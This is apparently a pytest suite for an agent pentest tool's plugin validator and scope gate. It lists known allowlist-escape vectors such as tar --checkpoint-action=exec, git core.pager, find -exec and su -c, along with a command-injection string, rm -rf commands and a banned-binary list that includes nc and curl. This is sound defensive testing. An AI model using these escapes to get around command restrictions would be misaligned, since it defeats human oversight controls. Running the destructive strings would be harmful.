PLUGIN_ESCAPES = [
    (["taskset", "1", "bash", "-c", "{x}"], "taskset takes a positional CPU mask; unwrap() treats it as the program"),
    (["taskset", "0x1", "sh", "-c", "{x}"], "same"),
    (["chrt", "1", "bash", "-c", "{x}"], "chrt not in WRAPPERS"),
    (["flock", "/tmp/l", "bash", "-c", "{x}"], "flock not in WRAPPERS"),
    (["flock", "/tmp/l", "{x}"], "flock runs its last argument as a command"),
    (["find", ".", "-exec", "sh", "-c", "{x}", ";"], "find -exec"),
    (["su", "-c", "{x}"], "su -c runs a command string"),
    (["runuser", "-u", "root", "--", "bash", "-c", "{x}"], "runuser"),
    (["watch", "{x}"], "watch runs its argument through sh -c"),
    (["script", "-qc", "{x}", "/dev/null"], "script -c"),
    (["csh", "-c", "{x}"], "csh not in SHELLS"),
    (["tcsh", "-c", "{x}"], "tcsh"),
    (["mksh", "-c", "{x}"], "mksh"),
    (["rbash", "-c", "{x}"], "rbash"),
    (["ksh93", "-c", "{x}"], "ksh93"),
    (["bash5", "-c", "{x}"], "bash5"),
    (["php8.2", "-r", "{x}"], "versioned php"),
    (["lua5.4", "-e", "{x}"], "versioned lua"),
    (["perl5.36", "-e", "{x}"], "versioned perl"),
    (["ruby3.1", "-e", "{x}"], "versioned ruby"),
    (["mawk", "{x}"], "mawk/nawk not in INTERPRETERS (awk system())"),
    (["nawk", "{x}"], "nawk"),
    (["sed", "-e", "{x}", "f"], "sed 'e' command"),
    (["expect", "-c", "{x}"], "expect"),
    (["tclsh", "{x}"], "tclsh"),
    (["pwsh", "-c", "{x}"], "powershell"),
    (["deno", "eval", "{x}"], "deno"),
    (["bun", "-e", "{x}"], "bun"),
    (["tar", "cf", "x", "--checkpoint=1", "--checkpoint-action=exec={x}", "f"], "tar checkpoint-action exec"),
    (["git", "-c", "core.pager={x}", "log"], "git core.pager"),
    (["vim", "-c", "{x}"], "vim"),
    (["gdb", "-batch", "-ex", "{x}"], "gdb"),
    (["make", "-f", "{x}"], "make"),
    (["ssh", "host", "{x}"], "ssh remote cmd"),
    (["docker", "exec", "c", "{x}"], "docker exec"),
]


@pytest.mark.parametrize("cmd", [c for c, why in PLUGIN_ESCAPES])
def test_plugin_validator_known_escapes(cmd):
    with pytest.raises(ValueError):
        validate_spec(_spec(cmd, ("x",) if any("{x}" in a for a in cmd) else ()), "t")


@pytest.mark.parametrize("bad", [
    {"name": "Bad"}, {"name": "x"}, {"name": "a" * 60}, {"name": "ok_name", "description": ""},
    {"name": "ok_name", "description": "d"},
    {"name": "ok_name", "description": "d", "command": [], },
    {"name": "ok_name", "description": "d", "command": "ls"},
    {"name": "ok_name", "description": "d", "command": ["ls"], "actions": {"a": {"command": ["ls"]}}},
    {"name": "ok_name", "description": "d", "command": ["ls", "{p}"]},
    {"name": "ok_name", "description": "d", "command": ["ls"], "params": {"p": {}}},
    {"name": "ok_name", "description": "d", "command": ["ls"], "risk": "bogus"},
    {"name": "ok_name", "description": "d", "command": ["ls"], "run_on": "mars"},
    {"name": "ok_name", "description": "d", "command": [None]},
    "not a mapping", None, 5, [],
])
def test_plugin_validator_rejects_malformed(bad):
    with pytest.raises(ValueError):
        validate_spec(bad, "t")


def _plugin(lab, cmd, params, run_on="kali", risk="network_active", **kw):
    spec = validate_spec({"name": "t_plug", "description": "d", "command": cmd, "params": params, "run_on": run_on,
                          "risk": risk, **kw}, "t")
    return CommandPlugin(lab.cfg, lab.confirmer, lab.scope, lab.audit, spec)


def test_plugin_target_param_is_scope_checked(lab):
    p = _plugin(lab, ["curl", "-sI", "{t}"], {"t": {"description": "t", "target": True}})
    res = p.run(t="http://8.8.8.8/")
    assert res.blocked and not lab.calls
    res = p.run(t="http://172.30.0.12/")
    assert not res.blocked and lab.calls


@pytest.mark.parametrize("value", ["-oN x", "--script=x", "8.8.8.8\n172.30.0.5", "a\x00b", "x" * 600, ""])
def test_plugin_param_values_are_sanitised(lab, value):
    p = _plugin(lab, ["curl", "-sI", "{t}"], {"t": {"description": "t", "target": True}})
    with pytest.raises(ToolError):
        p.plan({"t": value})


def test_plugin_value_is_single_argv_item(lab):
    p = _plugin(lab, ["echo", "{t}"], {"t": {"description": "t"}}, run_on="host", risk="read")
    plan = p.plan({"t": "a; rm -rf / $(id) `id`"})
    assert plan.argv == ["echo", "a; rm -rf / $(id) `id`"]


def test_plugin_network_command_without_target_flag_is_still_checked(lab):
    p = _plugin(lab, ["curl", "-s", "{u}"], {"u": {"description": "url"}})
    plan = p.plan({"u": "http://8.8.8.8/"})
    assert plan.targets or plan.confirm


def test_plugin_destructive_and_exploit_flags_come_from_command(lab):
    p = _plugin(lab, ["rm", "-rf", "{t}"], {"t": {"description": "t"}}, run_on="host", risk="write")
    assert p.plan({"t": "x"}).destructive
    p = _plugin(lab, ["sqlmap", "-u", "{t}"], {"t": {"description": "t", "target": True}})
    assert p.plan({"t": "http://172.30.0.12/"}).exploit


def test_plugin_risk_reflects_action(lab):
    spec = validate_spec({"name": "t_multi", "description": "d", "run_on": "host", "actions": {
        "a": {"command": ["ls"], "risk": "read"}, "b": {"command": ["ls", "-l"], "risk": "destructive"}},
        "params": {}}, "t")
    p = CommandPlugin(lab.cfg, lab.confirmer, lab.scope, lab.audit, spec)
    assert p.risk == "destructive"
    p.plan({"action": "a"})
    assert p.risk == "read"
    res = p.run(action="b")
    assert res.blocked and not lab.calls       # destructive: confirmer says no


def test_repo_plugins_all_validate_and_have_no_shell():
    for f in sorted((ROOT / "plugins").glob("*.yaml")):
        spec = validate_spec(yaml.safe_load(f.read_text()), f.name)
        for a in spec["actions"].values():
            assert a["command"][0] not in ("bash", "sh")


# ================================================================================================
# 6. BaseTool.run gate semantics
# ================================================================================================
def test_active_scanning_off_blocks_network_tools(lab):
    data = copy.deepcopy(SCOPE_DATA)
    data["active_scanning"] = False
    t = KaliShell(lab.cfg, lab.confirmer, Scope(data, make_resolver()), lab.audit)
    res = t.run(command="nmap 172.30.0.5")
    assert res.blocked and not lab.calls


def test_empty_require_confirmation_disables_prompts_by_design(lab):
    """Documented behaviour: removing 'out_of_scope' from scope.yaml makes OOS targets a hard block, not a prompt."""
    data = copy.deepcopy(SCOPE_DATA)
    data["require_confirmation_for"] = []
    t = KaliShell(lab.cfg, lab.confirmer, Scope(data, make_resolver()), lab.audit)
    res = t.run(command="nmap 8.8.8.8")
    assert res.blocked and not lab.calls and not lab.confirmer.prompts


def test_confirm_yes_lets_out_of_scope_run_but_never_excluded(lab):
    lab.confirmer.answer = True
    t = lab.mk(KaliShell)
    assert t.run(command="nmap 8.8.8.8").ok and lab.calls
    lab.calls.clear()
    res = t.run(command="nmap 172.30.0.1")
    assert res.blocked and not lab.calls


def test_destructive_requires_confirmation_even_in_scope(lab):
    outcome, _ = lab.gate("rm -rf /tmp/work")
    assert outcome == "CONFIRM"
    lab.confirmer.answer = True
    res = lab.mk(KaliShell).run(command="rm -rf /tmp/work")
    assert res.ok and lab.calls


def test_confirmer_exception_counts_as_no(lab):
    class Boom:
        def confirm(self, p):
            raise RuntimeError("gui died")
    t = KaliShell(lab.cfg, Boom(), lab.scope, lab.audit)
    assert t.run(command="nmap 8.8.8.8").blocked and not lab.calls


def test_no_confirmer_counts_as_no(lab):
    t = KaliShell(lab.cfg, None, lab.scope, lab.audit)
    assert t.run(command="rm -rf /tmp/x").blocked and not lab.calls


def test_audit_log_written_for_blocked_and_allowed(lab):
    lab.mk(KaliShell).run(command="nmap 8.8.8.8")
    lab.mk(KaliShell).run(command="nmap 172.30.0.5")
    rows = [__import__("json").loads(ln) for ln in Path(lab.cfg["tools"]["audit_log"]).read_text().splitlines()]
    assert (
        len(rows) == 2 and rows[0]["scope_decision"].startswith("blocked") and rows[1]["scope_decision"] == "in_scope"
    )


def test_config_tools_section_sane():
    cfg = load_config()
    assert cfg["tools"]["shell"]["default_target"] in ("kali", "host")
    assert "rm" not in cfg["tools"]["shell"]["host_allowlist"]
    for banned in ("bash", "sh", "python3", "sudo", "env", "find", "xargs", "awk", "sed", "tee", "dd", "curl", "nc"):
        assert banned not in cfg["tools"]["shell"]["host_allowlist"], banned
    f = cfg["tools"]["files"]
    for must in ("scope.yaml", "config.yaml", "tools", "core", "agent", "logs"):
        assert must in f["write_deny"]
    for must in (".git", ".venv", ".env"):
        assert must in f["deny"]
    assert cfg["tools"]["scope_file"] == "scope.yaml"
    assert cfg["tools"]["plugins"]["allow_python"] in (True, False)
